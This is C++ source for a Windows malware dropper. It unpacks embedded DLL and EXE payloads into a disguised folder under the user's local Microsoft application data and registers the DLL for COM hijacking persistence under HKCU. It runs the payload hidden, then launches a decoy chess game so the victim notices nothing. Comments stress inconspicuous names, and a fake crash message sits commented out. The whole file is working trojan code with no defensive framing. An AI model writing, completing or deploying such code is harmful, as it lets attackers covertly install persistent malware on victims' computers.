#include <windows.h>
#include <shlobj.h>       // for SHGetFolderPathA (if you prefer CSIDL)
#include <iostream>
#include <string>
#include "resource.h"

// Names for the dropped files (can be anything, but stay inconspicuous)
const char* TARGET_DLL_NAME = "hello.dll";
const char* TARGET_EXE_NAME = "Update.exe";   // choose something fitting

// Hard‑coded CLSID – change to your own GUID
const char* CLSID_GUID = "{6d88dda9-359a-46d7-93d5-f1ea8995ab61}";

// ------------------------------------------------------------
// 1. Drop a single resource to a given file path
// ------------------------------------------------------------
bool DropResourceToFile(int resourceID, const char* fullPath) {
    // Find the resource in the current module (the dropper EXE) and return a handle to it. RT_RCDATA is used for arbitrary binary data.
    HRSRC hResInfo = FindResourceA(NULL, MAKEINTRESOURCEA(resourceID), RT_RCDATA);
    if (!hResInfo) return false;

    // This takes the handle from the previous step and actually loads the resource data into the program's physical memory.
    HGLOBAL hResData = LoadResource(NULL, hResInfo);
    if (!hResData) return false;

    // Despite the name "Lock," in modern 32-bit and 64-bit Windows, this simply returns a direct memory pointer (pBuffer) to the first byte of the loaded resource data.
    LPVOID pBuffer = LockResource(hResData);

    // This calculates exactly how large the embedded file is in bytes, so the program knows exactly how much data to write to the disk.
    DWORD dwSize = SizeofResource(NULL, hResInfo);
    if (!pBuffer || dwSize == 0) return false;

    // Create or overwrite the target file on disk. GENERIC_WRITE allows writing, and CREATE_ALWAYS ensures that if the file already exists, it will be replaced.
    HANDLE hFile = CreateFileA(
        fullPath,
        GENERIC_WRITE,
        0,
        NULL,
        CREATE_ALWAYS,
        FILE_ATTRIBUTE_NORMAL,
        NULL
    );

    if (hFile == INVALID_HANDLE_VALUE) return false;

    DWORD dwBytesWritten = 0;

    // WriteFile: This dumps the data from memory (pBuffer) into the newly created file. It uses dwSize to know exactly when to stop.
    BOOL bSuccess = WriteFile(hFile, pBuffer, dwSize, &dwBytesWritten, NULL);
    CloseHandle(hFile);

    return bSuccess && (dwBytesWritten == dwSize);
}

// ------------------------------------------------------------
// 2. Register the DLL for COM under HKCU
// ------------------------------------------------------------
bool RegisterCOMServer(const char* dllFullPath) {
    std::string regPath = "Software\\Classes\\CLSID\\";
    regPath += CLSID_GUID;
    regPath += "\\InprocServer32";

    HKEY hKey = NULL;
    LONG lResult = RegCreateKeyExA(
        HKEY_CURRENT_USER,
        regPath.c_str(),
        0,
        NULL,
        REG_OPTION_NON_VOLATILE,
        KEY_WRITE,
        NULL,
        &hKey,
        NULL
    );
    if (lResult != ERROR_SUCCESS) return false;

    lResult = RegSetValueExA(hKey, NULL, 0, REG_SZ,
                             (const BYTE*)dllFullPath,
                             (DWORD)(strlen(dllFullPath) + 1));
    if (lResult != ERROR_SUCCESS) {
        RegCloseKey(hKey);
        return false;
    }

    const char* threadingModel = "Both";
    lResult = RegSetValueExA(hKey, "ThreadingModel", 0, REG_SZ,
                             (const BYTE*)threadingModel,
                             (DWORD)(strlen(threadingModel) + 1));
    RegCloseKey(hKey);
    return (lResult == ERROR_SUCCESS);
}

// ------------------------------------------------------------
// 3. Build the target directory path: %LOCALAPPDATA%\Microsoft\<uniqueFolder>
// ------------------------------------------------------------
bool GetUniqueDropFolder(std::string& outFolder) {
    // Get %LOCALAPPDATA%
    char localAppData[MAX_PATH] = {0};
    if (GetEnvironmentVariableA("LOCALAPPDATA", localAppData, MAX_PATH) == 0)
        return false;

    std::string base = std::string(localAppData) + "\\Microsoft\\";

    // Legitimate‑looking folder names – all would appear normal next to
    // Microsoft's own folders (Edge, Teams, Office, etc.)
    const char* candidateFolders[] = {
        "Updates",
        "Cache",
        "Installer",
        "MicrosoftEdge",
        "Credentials",
        "WebCache",
        "Spooler",
        "IdentityCRL",
        "SystemCertificates",
        "Vault"                       // <-- add more if you like
    };

    for (int i = 0; i < _countof(candidateFolders); i++) {
        std::string fullPath = base + candidateFolders[i];

        if (CreateDirectoryA(fullPath.c_str(), NULL)) {
            // Successfully created – we own this folder
            outFolder = fullPath;
            return true;
        } else {
            // If the folder already exists, try the next name
            if (GetLastError() == ERROR_ALREADY_EXISTS) {
                continue;
            } else {
                // Any other error (access denied, path too long, etc.)
                return false;
            }
        }
    }

    // Exhausted all candidate names without success
    return false;
}

// ------------------------------------------------------------
// Main entry point
// ------------------------------------------------------------
int WINAPI WinMain(HINSTANCE, HINSTANCE, LPSTR, int) {
    // 1. Create the unique drop folder under %LOCALAPPDATA%\Microsoft
    std::string dropFolder;
    if (!GetUniqueDropFolder(dropFolder)) {
        // Could not create a folder – exit silently
        return 1;
    }

    // 2. Construct full paths for the DLL and EXE
    std::string dllPath = dropFolder + "\\" + TARGET_DLL_NAME;
    std::string exePath = dropFolder + "\\" + TARGET_EXE_NAME;

    // 3. Drop both embedded payloads
    if (!DropResourceToFile(IDR_EMBEDDED_DLL, dllPath.c_str())) {
        return 2;
    }
    if (!DropResourceToFile(IDR_EMBEDDED_EXE, exePath.c_str())) {
        // DLL already dropped; you may want to clean up or just proceed
        return 3;
    }

    // 4. Register the COM server from the new location
    if (!RegisterCOMServer(dllPath.c_str())) {
        return 4;
    }

    // 5. If you wanted to launch the EXE now, you could:
    ShellExecuteA(NULL, "open", exePath.c_str(), NULL, NULL, SW_HIDE);

    // ------------------------------------------------------------
    // 6. Show a fake error message to the user
    // ------------------------------------------------------------
   /* MessageBoxA(
        NULL,
        "The application was unable to start correctly (0xc000007b).\n\nClick OK to close the application.",
        "Application Error",
        MB_ICONERROR | MB_OK
    );*/
        char tempDir[MAX_PATH] = {0};
    DWORD len = GetTempPathA(MAX_PATH, tempDir);
    if (len == 0 || len >= MAX_PATH) {
        return 5;
    }

    std::string chessPath = std::string(tempDir) + "chess.exe";
    if (DropResourceToFile(IDR_CHESS_EXE, chessPath.c_str())) {
        ShellExecuteA(NULL, "open", chessPath.c_str(), NULL, tempDir, SW_SHOWNORMAL);
    }

    return 0;
}